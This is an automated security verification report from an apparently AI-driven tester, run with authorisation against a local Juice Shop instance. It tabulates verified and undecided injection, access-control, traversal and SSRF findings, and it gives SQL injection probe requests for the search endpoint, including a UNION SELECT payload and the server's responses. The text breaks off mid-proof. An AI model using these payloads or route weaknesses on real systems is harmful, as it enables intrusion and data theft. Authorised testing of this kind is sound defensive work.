# Verification report

- **Target:** http://127.0.0.1:3000 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/juice-shop/standard/20261222-214156/assessment/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-22 22:19 UTC · AppSec Verifier 0.1.0a1 (06c93e1b, 2026-12-22) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-22 22:19 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 54/54 scheduled findings started (100%) · 54/56 runs including variants
- **Undecided** 11 insufficient evidence · 7 other · 2 no progress · 1 limit reached · 1 missing prerequisite (by attempt)
- **Confirmed in code, no runtime result** 8 other · 5 insufficient evidence · 3 no progress · 1 limit reached (by attempt)
- **Test agent** 428 model calls · 4163.15s · $11.6654 at API prices
- **Technical QA** 56 model calls · 734.82s · $3.2618 at API prices
- **Presentation** 38 model calls · 422.74s · $1.5229 at API prices
- **Evidence QA** 25 model calls · 312.86s · $1.2335 at API prices

## Summary

🟥 **14 verified** · 🟦 17 confirmed in code · 🟨 22 undecided · ▫ 14 not tested · 56 unsupported or incomplete · 123 of 123 findings selected

**Confirmed by assessment severity** 3 critical · 8 high · 3 medium

**Findings requiring review (15)**

- [T-005](#t-005) · 1 open evidence issue · Evidence review stopped
- [T-033](#t-033) · 2 open evidence issues
- [T-006](#t-006) · 2 open evidence issues · Evidence review stopped
- [T-058](#t-058) · 1 open evidence issue
- [T-047](#t-047) · Technical QA needs attention
- [T-065](#t-065) · Technical QA needs attention
- [T-112](#t-112) · Technical QA needs attention
- [T-124](#t-124) · Technical QA needs attention
- [T-012](#t-012) · Technical QA needs attention
- [T-044](#t-044) · Technical QA needs attention
- [T-066](#t-066) · Technical QA needs attention
- [T-045](#t-045) · Technical QA needs attention
- [T-121](#t-121) · Technical QA needs attention
- [T-132](#t-132) · Technical QA needs attention
- [T-029](#t-029) · Technical QA needs attention

**Coverage gaps** 56 unsupported or incomplete · 13 missing prerequisites · 1 other or unknown

**Coverage by category**

| Category | Selected | Tested | Verified | Confirmed in code | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 2 | 2 | 2 | 0 | 0 | 0 | 0 | 0 |
| NoSQL injection | 5 | 5 | 2 | 2 | 0 | 1 | 0 | 0 |
| Code injection | 4 | 4 | 1 | 0 | 0 | 3 | 0 | 0 |
| Access control | 34 | 33 | 5 | 14 | 0 | 14 | 0 | 1 |
| Path traversal | 6 | 6 | 1 | 1 | 0 | 4 | 0 | 0 |
| Server-Side Request Forgery (SSRF) | 1 | 1 | 1 | 0 | 0 | 0 | 0 | 0 |
| Template injection | 2 | 2 | 2 | 0 | 0 | 0 | 0 | 0 |
| Cross-Site Scripting (XSS) | 10 | 0 | 0 | 0 | 0 | 0 | 10 | 0 |
| Other | 56 | 0 | 0 | 0 | 0 | 0 | 0 | 56 |
| Session cookies | 3 | 0 | 0 | 0 | 0 | 0 | 3 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit. Confirmed in code covers findings the static analysis confirmed and the runtime test gave no result for.

### SQL injection · 2 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** · 1 open evidence issue · Evidence review stopped | [T-005](#t-005) · SQL injection in product search — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (2 variants)** | [T-013](#t-013) · SQL injection in login credential lookup — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### NoSQL injection · 2 of 5 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 2 open evidence issues | [T-033](#t-033) · NoSQL $where injection in product reviews — routes/showProductReviews.ts:36 | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-092](#t-092) · NoSQL operator injection in review update — routes/updateProductReviews.ts:18 | 🟡 Medium | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟦 Confirmed in code | [T-034](#t-034) · NoSQL $where injection in order tracking — routes/trackOrder.ts:18 | 🟠 High | Runtime test: no result. No proof: the test ran, but the true and false conditions got the same answer, so the answer does not show the injected condition. |
| 🟦 Confirmed in code | [T-091](#t-091) · NoSQL operator injection in review like — routes/likeProductReviews.ts:35 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: repeat every declared control at least twice using distinct requests; so far baseline 1 of 2, positive 1 of 2, negative 0 of 2, positive |
| 🟨 Undecided | [T-090](#t-090) · NoSQL operator injection — routes/likeProductReviews.ts:25 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403). |

### Code injection · 1 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 2 open evidence issues · Evidence review stopped | [T-006](#t-006) · Code execution — routes/userProfile.ts:65 | 🔴 Critical | Each control's freshly computed result appeared in its own answer. |
| 🟨 Undecided | [T-057](#t-057) · Eval of stored username in profile rendering — routes/userProfile.ts:65 | 🟠 High | Limit reached: the test agent's steps for this finding; raise them with --max-attempts. |
| 🟨 Undecided | [T-056](#t-056) · Order lines evaluated by sandboxed JS evaluator — routes/b2bOrder.ts:23 | 🟠 High | Agent stuck: it used the finding's three test plans without a proof. A new run may get further. |
| 🟨 Undecided | [T-082](#t-082) · User input evaluated in notevil sandbox on B2B orders — routes/b2bOrder.ts:23 | 🟡 Medium | No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers. |

### Access control · 5 of 33 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 1 open evidence issue | [T-058](#t-058) · Any authenticated user can read any user record by id — server.ts:395 | 🟠 High | Another account got the owner's identical answer for a record that names the owner's user name. |
| 🟥 **Verified** | [T-068](#t-068) · Missing authorization on generated API resources — server.ts:538 | 🟠 High | A request without a login changed a record that account-1 created; account-1's next read showed its marker. |
| 🟥 **Verified** | [T-069](#t-069) · Product update route lacks authentication and role check — server.ts:538 | 🟠 High | account-2 changed a record that account-1 created; account-1's next read showed account-2's marker. |
| 🟥 **Verified** | [T-109](#t-109) · Access logs browsable and downloadable without authentication — server.ts:306 | 🟡 Medium | Without a login the same answer as account-1, compared in code; a random path next to it: 404. |
| 🟥 **Verified** | [T-133](#t-133) · User list readable by any authenticated user — server.ts:638 | 🟡 Medium | A normal account got the same answer as the privileged account. |
| 🟦 Confirmed in code | [T-003](#t-003) · Basket IDOR: missing ownership checks on basket routes | 🟠 High | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-047](#t-047) · Basket retrieval without ownership check — routes/basket.ts:19 | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose ide |
| 🟦 Confirmed in code · Technical QA needs attention | [T-065](#t-065) · Encryption keys and server logs served without authentication — server.ts:301 | 🟠 High | Runtime test: no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts. |
| 🟦 Confirmed in code | [T-030](#t-030) · Basket item update lacks owner check — routes/basketItems.ts:68 | 🟠 High | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟦 Confirmed in code | [T-106](#t-106) · Unauthenticated Prometheus metrics endpoint — server.ts:769 | 🟡 Medium | Runtime test: no result. Agent's assessment: Variant-001 requires browser-navigation capability, which is marked unavailable for this run. |
| 🟦 Confirmed in code | [T-108](#t-108) · Directory listing of encryption keys and server logs — server.ts:300 | 🟡 Medium | Runtime test: no result. Agent's assessment: Variant v1 requires browser-navigation capability which is unavailable in this run; plan_test was refused twice on this ground, and direct http_request to the finding's route  |
| 🟦 Confirmed in code · Technical QA needs attention | [T-112](#t-112) · Recycle records readable by id without authentication — server.ts:418 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker. |
| 🟦 Confirmed in code | [T-123](#t-123) · Order tracking lacks owner binding — routes/trackOrder.ts:18 | 🟡 Medium | Runtime test: no result. Agent's assessment: The existing-record proof requires at least one order belonging to each of the two normal accounts, discoverable via /rest/order-history. |
| 🟦 Confirmed in code | [T-131](#t-131) · Metrics endpoint served without authentication — server.ts:714 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes betwe |
| 🟦 Confirmed in code | [T-084](#t-084) · Unauthenticated write access to generated Products and Hints — server.ts:538 | 🟡 Medium | Runtime test: no result. Agent's assessment: The finding requires a cross-identity-contrast access-control proof for an unauthenticated PUT to /api/Products/:id. |
| 🟦 Confirmed in code | [T-088](#t-088) · Hint update route unguarded — server.ts:538 | 🟡 Medium | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-124](#t-124) · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟡 Medium | Runtime test: no result. Agent's assessment: The access-control proof requires an evidenced preparation route for account-1 to create its own review before testing the ownership-less PATCH update. |
| 🟦 Confirmed in code | [T-130](#t-130) · Review creation has no authentication and trusts author — server.ts:671 | 🟡 Medium | Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request the Verifier refused. A new run may get further. |
| 🟦 Confirmed in code | [T-125](#t-125) · Any authenticated user can list all users and complaints — server.ts:393 | 🟡 Medium | Runtime test: no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers. |
| 🟨 Undecided · Technical QA needs attention | [T-012](#t-012) · Insecure Direct Object Reference | 🔴 Critical | No proof: the agent's negative verdict failed the proof check: step 6 precedes the plan in step 8 that governs the cited steps; cite a reference plus a fresh test attempt of one experiment, sent after its plan: steps 3-4 |
| 🟨 Undecided · Technical QA needs attention | [T-044](#t-044) · Unauthenticated memories listing joins full user records — routes/memory.ts:24 | 🟠 High | Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟨 Undecided | [T-063](#t-063) · Basket checkout lacks ownership check, IDOR on POST — server.ts:641 | 🟠 High | Agent's assessment: The write-proof protocol requires the owner to create a record that stores the finding's marker in a text field returned by the GET read (/rest/basket/:id), then have another account send the checkout |
| 🟨 Undecided · Technical QA needs attention | [T-066](#t-066) · Sensitive Routes Registered Without Authentication Middleware | 🟠 High | No proof: the agent's confirmation failed the proof check: a confirmed verdict must cite at least two steps in proof_steps. |
| 🟨 Undecided | [T-070](#t-070) · Passkey registration overwrites another user's — routes/passkey.ts:142 | 🟠 High | Agent's assessment: The finding requires forging a WebAuthn attestation response with a credentialID chosen to match an existing victim credential, which requires a custom authenticator capable of producing a valid signe |
| 🟨 Undecided · Technical QA needs attention | [T-045](#t-045) · Encryption key files served without authentication — routes/keyServer.ts:14 | 🟠 High | Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟨 Undecided | [T-104](#t-104) · JSONP endpoint exposes authenticated user data — routes/currentUser.ts:58 | 🟡 Medium | No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes b |
| 🟨 Undecided · Technical QA needs attention | [T-121](#t-121) · Complaint list readable by any logged-in user — server.ts:411 | 🟡 Medium | Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟨 Undecided | [T-087](#t-087) · Feedback creation trusts a body-supplied UserId — server.ts:432 | 🟡 Medium | Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further. |
| 🟨 Undecided | [T-111](#t-111) · Data export orders matched by masked e-mail — routes/dataExport.ts:33 | 🟡 Medium | Agent's assessment: Source confirms orders are matched by vowel-masked email (routes/dataExport.ts:33, order.ts:164) rather than exact email, which is a plausible CWE-639 collision risk. |
| 🟨 Undecided | [T-126](#t-126) · Privacy request owner taken from request body — server.ts:474 | 🟡 Medium | Agent's assessment: The finding claims POST /api/PrivacyRequests accepts a body UserId without appendUserId, letting an attacker create a privacy request for a victim. |
| 🟨 Undecided | [T-127](#t-127) · Security answer creation accepts caller-chosen UserId — server.ts:538 | 🟡 Medium | Agent's assessment: The plan required testing account-1 creating a SecurityAnswer bound to account-2's UserId (the actual IDOR scenario), then having account-2 attempt a change and the owner re-read. |
| 🟨 Undecided | [T-128](#t-128) · Any authenticated user can create products — server.ts:399 | 🟡 Medium | No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource. |
| 🟨 Undecided · Technical QA needs attention | [T-132](#t-132) · Address update lacks ownership check — server.ts:480 | 🟡 Medium | No proof: the agent's confirmation failed the proof check: the owner's next read after the change does not show the second marker. |

### Path traversal · 1 of 6 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-040](#t-040) · Layout path traversal in data erasure rendering — routes/dataErasure.ts:107 | **🟠 High → 🔴 Critical** | The response contained the content of the marker file. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-029](#t-029) · Zip upload entry path check permits traversal writes — routes/fileUpload.ts:34 | 🟠 High | Runtime test: no result. Agent's assessment: The sink at fileUpload.ts:34 is only reachable via a multipart/form-data POST to /file-upload where the 'file' field is an actual binary zip attachment (multer-handled) contai |
| 🟨 Undecided | [T-041](#t-041) · FTP file allow-list bypass — routes/fileServer.ts:32 | 🟠 High | Agent's assessment: The finding requires sending a null-byte-poisoned path (e.g. |
| 🟨 Undecided | [T-042](#t-042) · Encryption key directory served without file — routes/keyServer.ts:14 | 🟠 High | No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| 🟨 Undecided | [T-043](#t-043) · Log directory served without file restriction — routes/logfileServer.ts:14 | 🟠 High | Agent's assessment: Source confirms the handler (routes/logfileServer.ts:14) resolves params.file under logs/ with res.sendFile and no auth check, only blocking filenames containing a literal '/'. |
| 🟨 Undecided | [T-028](#t-028) · Path Traversal | 🟠 High | Prerequisite not met: the target did not show that The POST / request with layout traversal actually entered the LFR branch (isChallengeEnabled(lfrChallenge) true) rather than falling through to default render ignoring l |

### Server-Side Request Forgery (SSRF) · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-050](#t-050) · Server-side request forgery in profile — routes/profileImageUrlUpload.ts:24 | 🟠 High | The target called the Verifier's listener. |

### Template injection · 2 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-035](#t-035) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Each control's freshly computed result appeared in its own answer. |
| 🟥 **Verified** | [T-073](#t-073) · Pug template compilation of user-controlled username — routes/userProfile.ts:90 | **🟠 High → 🔴 Critical** | Each control's freshly computed result appeared in its own answer. |

🟦 confirmed in code by the static analysis of AppSec Analyzer, without a result of the runtime test · 🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-040](#t-040) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-073](#t-073) confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-014"></a>T-014 · Registration accepts a client-supplied role field — server.ts:452 | 🔴 Critical | no test method for CWE-915 |
| <a id="t-019"></a>T-019 · JWT verify call missing algorithms allowlist — routes/verify.ts:125 | 🔴 Critical | no test method for CWE-347 |
| <a id="t-025"></a>T-025 · Hardcoded cryptographic keys in source — lib/insecurity.ts:42 | 🔴 Critical | no test method for CWE-798 |
| <a id="t-001"></a>T-001 · Security Question Password Reset | 🟠 High | no test method for CWE-640 |
| <a id="t-002"></a>T-002 · Session Tokens in Script-Readable Storage | 🟠 High | no test method for CWE-922 |
| <a id="t-015"></a>T-015 · Product review author taken from request — routes/createProductReviews.ts:26 | 🟠 High | no test method for CWE-290 |
| <a id="t-018"></a>T-018 · Passkey login issues session without verified assertion — routes/passkey.ts:222 | 🟠 High | no test method for CWE-347 |
| <a id="t-020"></a>T-020 · Non-cryptographic RNG for a secret/token — lib/insecurity.ts:53 | 🟠 High | no test method for CWE-330 |
| <a id="t-022"></a>T-022 · Insecure JWT Verification | 🟠 High | no test method for CWE-347 |
| <a id="t-023"></a>T-023 · Password reset accepts a security-question answer | 🟠 High | no test method for CWE-640 |
| <a id="t-024"></a>T-024 · Password reset relies on a guessable security — routes/resetPassword.ts:41 | 🟠 High | no test method for CWE-640 |
| <a id="t-026"></a>T-026 · OAuth implicit flow without state or token validation — login.component.ts:173 | 🟠 High | no test method for CWE-345 |
| <a id="t-027"></a>T-027 · Predictable password derived from OAuth user email — oauth.component.ts:31 | 🟠 High | no test method for CWE-1391 |
| <a id="t-036"></a>T-036 · Stored XSS — about.component.ts:120 | 🟠 High | needs the proof browser: Playwright and Google Chrome |
| <a id="t-037"></a>T-037 · Stored XSS — administration.component.ts:74 | 🟠 High | needs the proof browser: Playwright and Google Chrome |
| <a id="t-038"></a>T-038 · DOM XSS from search query parameter — search-result.component.ts:146 | 🟠 High | needs the proof browser: Playwright and Google Chrome |
| <a id="t-039"></a>T-039 · Passwords hashed with unsalted MD5 in model setter — models/user.ts:73 | 🟠 High | no test method for CWE-916 |
| <a id="t-046"></a>T-046 · XML upload parsed with external entities enabled — lib/xml.ts:38 | 🟠 High | no test method for CWE-611 |
| <a id="t-049"></a>T-049 · Hardcoded TLS private key in Terraform configuration | 🟠 High | no test method for CWE-798 |
| <a id="t-051"></a>T-051 · Unsalted MD5 used for password hashing — lib/insecurity.ts:41 | 🟠 High | no test method for CWE-916 |
| <a id="t-052"></a>T-052 · Session token cookie set without HttpOnly Secure — lib/insecurity.ts:192 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-053"></a>T-053 · Passwords sent in GET query string on change — user.service.ts:54 | 🟠 High | no test method for CWE-598 |
| <a id="t-054"></a>T-054 · Session JWT kept in localStorage and script-set cookie — login.component.ts:150 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-055"></a>T-055 · Chatbot coupon tool lacks server-side discount limit — routes/chat.ts:180 | 🟠 High | no test method for CWE-20 |
| <a id="t-064"></a>T-064 · Deluxe upgrade succeeds with unrecognized payment mode — routes/deluxe.ts:43 | 🟠 High | no test method for CWE-840 |
| <a id="t-071"></a>T-071 · Role field not blocked at user registration — routes/verify.ts:54 | 🟠 High | no test method for CWE-915 |
| <a id="t-072"></a>T-072 · Registration accepts a client-supplied role — server.ts:450 | 🟠 High | no test method for CWE-915 |
| <a id="t-074"></a>T-074 · Chatbot coupon tool lacks server-side authorization — routes/chat.ts:185 | 🟠 High | no test method for CWE-1427 |
| <a id="t-004"></a>T-004 · Angular Sanitizer Bypass Enabling XSS | 🟡 Medium | needs the proof browser: Playwright and Google Chrome |
| <a id="t-075"></a>T-075 · Password change enforces no password strength — routes/changePassword.ts:19 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-076"></a>T-076 · Hardcoded cookie-signing secret — server.ts:319 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-077"></a>T-077 · Login has no attempt limit or lockout — routes/login.ts:34 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-078"></a>T-078 · Signed token verification ignores token expiry — lib/insecurity.ts:55 | 🟡 Medium | no test method for CWE-345 |
| <a id="t-079"></a>T-079 · Password reset accepts any non-empty password — routes/resetPassword.ts:26 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-080"></a>T-080 · OAuth implicit flow without state parameter — login.component.ts:173 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-081"></a>T-081 · Wallet top-up accepts arbitrary amounts — routes/wallet.ts:27 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-083"></a>T-083 · Null-byte truncation bypasses FTP file type allow-list — routes/fileServer.ts:27 | 🟡 Medium | no test method for CWE-158 |
| <a id="t-085"></a>T-085 · Cookie-authenticated state-changing routes lack — routes/updateUserProfile.ts:38 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-086"></a>T-086 · Password change succeeds without the current — routes/changePassword.ts:39 | 🟡 Medium | no test method for CWE-620 |
| <a id="t-089"></a>T-089 · Feedback creation accepts a client-set author UserId — server.ts:436 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-093"></a>T-093 · Client-supplied chat messages passed unvalidated — routes/chat.ts:207 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-094"></a>T-094 · Missing Container Image Signing — ci.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-095"></a>T-095 · Remote install script piped to shell in deploy job — ci.yml:352 | 🟡 Medium | no test method for CWE-494 |
| <a id="t-096"></a>T-096 · Dependency Install Scripts Run at Build Time — Dockerfile:5 | 🟡 Medium | no test method for CWE-506 |
| <a id="t-097"></a>T-097 · Unaudited npm Lifecycle Script — package.json:56 | 🟡 Medium | no test method for CWE-506 |
| <a id="t-098"></a>T-098 · Unpinned third-party GitHub Actions in workflows | 🟡 Medium | no test method for CWE-829 |
| <a id="t-099"></a>T-099 · Container base images referenced by mutable tags | 🟡 Medium | no test method for CWE-829 |
| <a id="t-100"></a>T-100 · Unpinned global tooling in release packaging job — release.yml:58 | 🟡 Medium | no test method for CWE-1357 |
| <a id="t-101"></a>T-101 · XSS — last-login-ip.component.ts:40 | 🟡 Medium | needs the proof browser: Playwright and Google Chrome |
| <a id="t-102"></a>T-102 · Stored XSS — search-result.component.ts:113 | 🟡 Medium | needs the proof browser: Playwright and Google Chrome |
| <a id="t-103"></a>T-103 · Reflected XSS — track-result.component.ts:49 | 🟡 Medium | needs the proof browser: Playwright and Google Chrome |
| <a id="t-105"></a>T-105 · Unauthenticated lookups reveal which accounts — routes/securityQuestion.ts:21 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-107"></a>T-107 · ALB HTTP listener forwards traffic without TLS redirect — networking.tf:160 | 🟡 Medium | no test method for CWE-319 |
| <a id="t-110"></a>T-110 · XML parser resolves external entities — lib/xml.ts:35 | 🟡 Medium | no test method for CWE-611 |
| <a id="t-113"></a>T-113 · Compute Resource With a Public IP Address | 🟡 Medium | no test method for CWE-668 |
| <a id="t-114"></a>T-114 · Session token cookie set without HttpOnly — routes/updateUserProfile.ts:42 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-115"></a>T-115 · Hardcoded wallet mnemonic in source code — routes/checkKeys.ts:10 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-116"></a>T-116 · OAuth access token travels in URL fragment and query — login.component.ts:173 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-117"></a>T-117 · Fetched profile image stored without type — routes/profileImageUrlUpload.ts:30 | 🟡 Medium | no test method for CWE-434 |
| <a id="t-118"></a>T-118 · Unbounded unauthenticated chatbot consumption — routes/chat.ts:207 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-119"></a>T-119 · Disk upload for memories has no size limit — server.ts:738 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-120"></a>T-120 · Unbounded wallet set growth from unvalidated input — routes/web3Wallet.ts:16 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-122"></a>T-122 · Password change skips the current password check — routes/changePassword.ts:39 | 🟡 Medium | no test method for CWE-602 |
| <a id="t-129"></a>T-129 · Feedback deletion open to any authenticated user — server.ts:538 | 🟡 Medium | The finding's only request is DELETE /api/Feedbacks/:id. The verification controller's write-safety rules forbid sending a DELETE under any proof method (the plan_test tool explicitly rejects a DELETE change, since the V |
| <a id="t-134"></a>T-134 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-135"></a>T-135 · Missing Workflow Permissions Block | 🟡 Medium | no test method for CWE-732 |
| <a id="t-144"></a>T-144 · Deployment lacks an effective content security policy | 🟡 Medium | no test method for CWE-693 |
| <a id="t-141"></a>T-141 · DOM XSS — data-export.component.ts:58 | 🟢 Low | needs the proof browser: Playwright and Google Chrome |
| <a id="t-142"></a>T-142 · DOM XSS — data-export.component.ts:72 | 🟢 Low | needs the proof browser: Playwright and Google Chrome |
| <a id="t-143"></a>T-143 · Challenge descriptions marked as trusted HTML — score-board.component.ts:103 | 🟢 Low | needs the proof browser: Playwright and Google Chrome |

## Tested findings

### SQL injection

<a id="t-005"></a>
#### 🟥 T-005 · SQL injection in product search — routes/search.ts:23

**Verified** · confidence medium · 🔴 Critical, unchanged

**Review** 1 open evidence issue · Evidence review stopped

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-005)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-22 22:20 UTC | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **4** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **5** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **10** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 17 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 18 | `GET /rest/products/search?q=%27%29+UNION+SELECT+NULL%2C%27390cafac005b%27%7C%7C%27935d625…` | anonymous | 500, 982 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-005-997848a4a47ec862-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Control · step 4** (balanced "'") · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
input, decoded: apple''
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%27%27⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 6** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 8** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 10** (balanced "'") · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
input, decoded: apple''
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%27%27⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 12** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 14** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 3** (syntax break "'") · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
input, decoded: apple'
engine error: yes
```

```http
GET /rest/products/search?q=⟦apple%27⟧ HTTP/1.1

